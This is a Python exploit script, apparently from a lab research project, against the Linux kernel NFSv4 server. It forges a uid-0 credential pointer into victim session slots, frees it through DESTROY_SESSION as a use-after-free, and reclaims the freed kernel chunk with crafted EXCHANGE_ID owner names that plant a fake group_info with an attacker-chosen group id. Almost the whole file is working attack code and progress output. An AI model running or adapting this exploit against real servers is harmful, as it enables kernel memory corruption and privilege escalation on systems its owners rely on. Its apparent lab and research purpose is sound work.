#!/usr/bin/env python3
"""uid0_reclaim2.py -- over-release cache(0).gi and reclaim its kmalloc-16
chunk with a 16-byte EXCHANGE_ID owner name, WITHOUT any per-slot store on the
forged successors.

Why this variant: the earlier free_slot() route (cachethis=0 store on the
forged successor) reproducibly oopsed in nfsd4_sequence_done -> kfree with a
garbage cr_principal (the hazard the BRIEF documents).  DESTROY_SESSION frees
the slot creds in free_session_slots() (5.10 nfs4state.c:1609-1617) via
free_svc_cred(), i.e. put_group_info() + kfree(principal) with no store path.

Sessions:
  H  holder session: slot 0 carries AUTH_UNIX(uid 0); it is NEVER destroyed
     and supplies the leaked A = cache(0).gi plus one real ref.
  V  victim session (uids 4242+i): A is forged into TWO successors (the OOB
     tag writes a clean cred: principal=0).  V has NO real uid-0 ref.
     DESTROY(V) then does put(A) twice -> usage 2 -> 0 -> kfree(A).
Cache ref + H slot ref = 2, so exactly two forged frees are needed.

Then EXCHANGE_ID owner names of 16 bytes are sent; payload is a fake
group_info {usage=1, ngroups=1, gid[0]=G}.

LAB ONLY: leaves cache(0).gi dangling -> reset the VM afterwards.
"""
import json
import os
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("TF_HOST", "10.0.3.50")
PORT = int(sys.argv[2] if len(sys.argv) > 2 else os.environ.get("TF_PORT", "2049"))
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
os.environ.setdefault("TF_PREFLIGHT", "0")
os.environ.setdefault("BOOT_ID", "r2%d" % int(time.time()))
os.environ.setdefault("TF_LIVE_JSONL", "/tmp/r2_%s.jsonl" % os.environ["BOOT_ID"])
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
HERE = os.path.dirname(os.path.abspath(__file__))
EXP = os.environ.get("EXP_DIR", "/home/lab/nfs2root/experiments")
for p in (EXP, HERE):
    if p not in sys.path:
        sys.path.insert(0, p)
import tf2_endgame2 as T                                      # noqa: E402
import zf_exploit3 as Z                                       # noqa: E402
import cl_util as U                                           # noqa: E402

NATT = int(os.environ.get("RC_ATTEMPTS", "64"))
GID0 = int(os.environ.get("RC_GID", "424242"))


def usage(addr):
    try:
        return struct.unpack("<iI", T.KCX.read(addr, 8))
    except Exception:                                          # noqa: BLE001
        return None


def read16(addr):
    try:
        return T.KCX.read(addr, 16)
    except Exception:                                          # noqa: BLE001
        return None


def exch_name(name):
    c = Z.Transport(HOST, PORT, {}, "rcclaim")
    try:
        body = (Z.p32(Z.OP_EXCHANGE_ID)
                + Z.p64(int.from_bytes(os.urandom(8), "big"))
                + Z.opaque(name) + Z.p32(0) + Z.p32(0) + Z.p32(0))
        st, rb, _f = c.call(Z.compound(b"", [body]), label="r2_xid")
        st2, ops = Z.walk(rb)
        return st2, (ops[0][1] if ops else None)
    finally:
        try:
            c.close()
        except Exception:                                      # noqa: BLE001
            pass


def sess_of(T, sid):
    for _ in range(4):
        sl = T.KCX.sess(sid)
        if sl:
            return sl
        time.sleep(2)
    return None


def main():
    if not T.KCX.on:
        print("[!] need TF_KC=1 root", flush=True)
        return 3
    ch = T._new_chain()
    # V FIRST: the slow victim build + wire map.  The uid-0 holder session is
    # created only afterwards, so its lease cannot expire while V is built
    # (its slot holds a real ref to A; an expiry before the forged frees would
    # make the second put a double free -> laundromat spinlock, measured).
    sid = T.build_victim(ch, None, index=0)
    offmap, _b, info = T.wire_map(ch, sid)
    if offmap is None:
        print("[!] wire_map: %s" % (info,), flush=True)
        return 3
    ch.map_offsets(sid, offmap)
    sl = sess_of(T, sid)
    if not sl:
        return 3
    recs = {i: U.read_slot(T, Z, sl, i) for i in sorted(offmap)}
    pairs = [(w, t) for (w, t) in ch.pairs.get(sid, []) if recs.get(t)]

    # H: holder session with uid 0, created late (fresh lease)
    sid_h, _c, _r = ch.new_slot_session(ch.p.maxresp_cached, T.SLOTS, "holder")
    sl_h = sess_of(T, sid_h)
    if not sl_h:
        return 3
    if U.hold_uid(ch, T, Z, sid_h, 0, 0) != Z.E_OK:
        print("[!] hold uid0 failed", flush=True)
        return 3
    A = U.read_slot(T, Z, sl_h, 0)["gi"]
    print("[*] holder sid=%s A=cache(0).gi=%#x usage=%s align16=%d align64=%d"
          % (sid_h.hex(), A, usage(A), A & 0xF, A & 0x3F), flush=True)
    print("[*] victim sid=%s pairs=%d usage(A) before=%s"
          % (sid.hex(), len(pairs), usage(A)), flush=True)
    nrel = int(os.environ.get("RC_RELEASES", "2"))
    done = 0
    for w, t in pairs:
        if done >= nrel:
            break
        st1, _q, _x = T.store_sweep(ch, sid, w, T.C2.build_arm(T.ARM_DATALEN),
                                    "r2a1_%d" % done, 1)
        if st1 not in Z.STORE_OK:
            continue
        v = Z.seqid_after_store(64)
        if v is not None:
            ch.seqid[(sid, t)] = v
        st2, _q, _x = T.store_sweep(
            ch, sid, w, T.tag_short_gi(A, recs[t]["uid"], recs[t]["gid"]),
            "r2a2_%d" % done, 1)
        v = Z.seqid_after_store(42)
        if v is not None:
            ch.seqid[(sid, t)] = v
        chk = U.read_slot(T, Z, sl, t)
        if not chk or chk["gi"] != A or chk["principal"] != 0:
            print("[.] pair %d->%d forged cred not clean (gi=%#x pri=%#x): skip"
                  % (w, t, chk["gi"] if chk else 0,
                     chk["principal"] if chk else 0), flush=True)
            continue
        done += 1
        print("[*] forged A into slot %d (via %d): uid=%#x pri=%#x"
              % (t, w, chk["uid"], chk["principal"]), flush=True)
    if done < nrel:
        print("[!] only %d/%d forged" % (done, nrel), flush=True)
        return 3
    # SAFETY SCAN: DESTROY frees EVERY V slot cred; abort if any has a
    # nonzero principal (kfree hazard) or the read-only GROUP_INFO pointer.
    recs2 = {i: U.read_slot(T, Z, sl, i) for i in sorted(offmap)}
    bad = [(i, q["principal"], q["gi"]) for i, q in recs2.items()
           if q["principal"] != 0 or q["gi"] == 0xfffffe0000000008]
    if bad:
        print("[!] refusing DESTROY: %d slot(s) with unsafe cred: %s"
              % (len(bad), [(i, hex(p), hex(g)) for i, p, g in bad[:5]]),
              flush=True)
        return 3
    print("[*] all %d V slots clean; usage(A) before DESTROY=%s "
          "(cache + holder slot = 2 expected)" % (len(recs2), usage(A)),
          flush=True)
    dst, _rb, _f = ch.cn.call([Z.p32(Z.OP_DESTROY) + sid], label="r2_destroy")
    print("[*] DESTROY(V) -> %s; usage(A)=%s" % (dst, usage(A)), flush=True)
    raw = read16(A)
    print("[*] A raw now: %s" % (raw.hex() if raw else None), flush=True)

    payload = struct.pack("<iII", 1, 1, GID0) + b"\x00" * 4
    print("[*] reclaim with %d 16-byte EXCHANGE_ID names, payload=%s"
          % (NATT, payload.hex()), flush=True)
    hit = None
    for k in range(NATT):
        name = payload if k == 0 else (struct.pack("<iII", 1, 1, GID0 + k)
                                        + b"\x00" * 4)
        try:
            st, _x = exch_name(name)
        except Exception as exc:                               # noqa: BLE001
            print("[!] attempt %d: %r" % (k, exc), flush=True)
            continue
        raw = read16(A)
        if raw is not None and raw == name:
            hit = (k, raw)
            break
        if k < 3 or k % 8 == 0:
            print("[.] attempt %d st=%s A=%s"
                  % (k, st, raw.hex() if raw else None), flush=True)
    if hit:
        k, raw = hit
        u, n = struct.unpack_from("<iI", raw, 0)
        g = struct.unpack_from("<I", raw, 8)[0]
        print("[RECLAIMED] attempt %d: A=%s" % (k, raw.hex()), flush=True)
        print("[*] fake group_info at A: usage=%d ngroups=%d gid0=%d"
              % (u, n, g), flush=True)
    else:
        print("[!] no EXCHANGE_ID name landed at A in %d attempts" % NATT,
              flush=True)
    out = "/tmp/uid0_reclaim2_%s.json" % os.environ["BOOT_ID"]
    json.dump(dict(A="%#x" % A, usage_before_destroy=2, destroy=dst,
                   payload=payload.hex(), hit=bool(hit),
                   hit_raw=hit[1].hex() if hit else None), open(out, "w"))
    print("[*] wrote %s" % out, flush=True)
    return 0 if hit else 2


if __name__ == "__main__":
    sys.exit(main())
